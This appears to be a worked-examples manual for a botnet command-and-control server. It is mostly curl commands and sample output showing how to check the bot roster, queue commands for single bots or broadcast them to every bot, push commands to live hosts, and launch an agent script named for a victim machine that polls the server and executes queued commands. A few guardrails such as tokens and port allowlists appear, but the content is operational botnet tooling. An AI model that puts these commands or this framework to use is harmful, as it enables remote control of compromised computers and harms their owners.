# Worked examples

Everything here assumes the server is running locally with a token:

```bash
export C2_TOKEN="$(cat /run/secrets/c2-token)"   # or wherever you keep it
export API="http://127.0.0.1:8080"
```

All authenticated calls use `-H "Authorization: Bearer $C2_TOKEN"`.

---

## 1. Status and roster

```bash
# liveness (no auth)
curl -s $API/ | jq
# {"auth_required": true, "service": "i2cncit-pcnc", "store_version": 2}

# status: is I2P up, is the magnet file there, how many bots
curl -s $API/check -H "Authorization: Bearer $C2_TOKEN" | jq

# full roster, local bots.txt plus everything merged from shared_bots/
curl -s $API/bots -H "Authorization: Bearer $C2_TOKEN" | jq -r '.[]'
```

Expected `/check` output:

```json
{
  "auth_required": true,
  "bots_total": 3,
  "i2p_ok": true,
  "magnet_file_found": true,
  "magnet_links": 2,
  "shared_bots_folder": true
}
```

## 2. Queue a command for one bot

```bash
BOT="lab-pc_0a1b2c3d4e"      # exactly what the agent prints as BOT_ID

curl -sX POST $API/sendcmd -H "Authorization: Bearer $C2_TOKEN" \
     -H 'Content-Type: application/json' \
     -d "{\"botid\": \"$BOT\", \"cmd\": \"ps:Get-Date\"}" | jq
```

The agent picks it up on its next poll (`BOT_POLL_INTERVAL`, 10s by default):

```json
{"botid": "lab-pc_0a1b2c3d4e", "status": "Command set."}
```

Read it back the way the agent does:

```bash
curl -s $API/getcmd/$BOT -H "Authorization: Bearer $C2_TOKEN" | jq
# {"botid": "...", "cmd": "ps:Get-Date", "id": "...:1", "owner": "..."}
```

Re-sending the same command changes `id`, which is how the agent knows to run
it again.

## 3. Queue a command for every bot

`/runall` is the polling broadcast: it queues one command under the special bot
id `*`, and every bot that polls receives it until it is overridden or cleared.

```bash
curl -sX POST $API/runall -H "Authorization: Bearer $C2_TOKEN" \
     -H 'Content-Type: application/json' -d '{"cmd": "whoami"}' | jq
# {"broadcast": "*", "status": "Broadcast command queued."}

curl -s $API/getcmd/any-bot-ever -H "Authorization: Bearer $C2_TOKEN" | jq
# {"cmd": "whoami", "id": "*:1", "owner": "*", "botid": "any-bot-ever"}

# a per-bot command always wins over the broadcast
curl -sX POST $API/sendcmd -H "Authorization: Bearer $C2_TOKEN" \
     -H 'Content-Type: application/json' \
     -d '{"botid": "lab-pc_0a1b2c3d4e", "cmd": "ipconfig"}' | jq
curl -s $API/getcmd/lab-pc_0a1b2c3d4e -H "Authorization: Bearer $C2_TOKEN" | jq
# {"cmd": "ipconfig", "owner": "lab-pc_0a1b2c3d4e", ...}

# stop the broadcast
curl -sX POST $API/clearcmd -H "Authorization: Bearer $C2_TOKEN" \
     -H 'Content-Type: application/json' -d '{"botid": "*"}' | jq
# {"cleared": true, "target": "*"}
```

## 4. Push a command to live bots right now

`/broadcast` dials every roster entry concurrently on `POST /run`, and reports
what it could not reach. It needs `C2_ALLOW_PRIVATE_TARGETS=1` when the bots
are on private ranges, and the agents must be listening on an allowlisted port
(`C2_ALLOWED_PORTS`, default `80,8080`).

```bash
curl -sX POST $API/broadcast -H "Authorization: Bearer $C2_TOKEN" \
     -H 'Content-Type: application/json' -d '{"cmd": "hostname"}' | jq
# {"failed": ["10.0.0.9 (ConnectionError)"], "sent": 2, "total": 3}
```

Failures name the entry and the reason; the log has the same detail.

## 5. Heartbeat

```bash
curl -s $API/heartbeat -H "Authorization: Bearer $C2_TOKEN" | jq
```

This pings the rostered hosts with a bounded worker pool rather than serially,
so it does not stall for `3 x timeout` seconds per unreachable bot.

## 6. Put a bot on the roster

Bots register themselves; the manual/peer routes are `bots.txt` and
`shared_bots/`. `bots.txt` is rewritten by the sync loop, so add entries by
hand only while the server is stopped.

```text
# bots.txt -- one identifier per line, "#" comments allowed
lab-pc_0a1b2c3d4e
10.0.0.9
```

## 7. Run the CLI

```bash
export C2_TOKEN="..."
export C2_PORT=8080               # only if you changed C2_PORT

python3 cli.py
# prompts for a target once, "1. List bots" / "3. Send command to one bot" ...
```

Targets are stored in `c2_ips.json` (git-ignored) and may include a port, e.g.
`10.0.0.5:8080`.

## 8. Agent checklist

```bash
C2_URL=http://10.0.0.5:8080        # the C2 this agent reports to
C2_TOKEN=...                      # must match the server
BOT_ALLOWED_C2=10.0.0.5           # only this C2 may push
BOT_POLL_INTERVAL=10
BOT_REDACT_OUTPUT=1
BOT_PORT=80
python3 examplebotforvictim.py     # prints "Agent started as <hostname>_<mac>"
```

On start-up the agent registers, then polls; it executes a queued command once
per change of the `id` from `/getcmd`.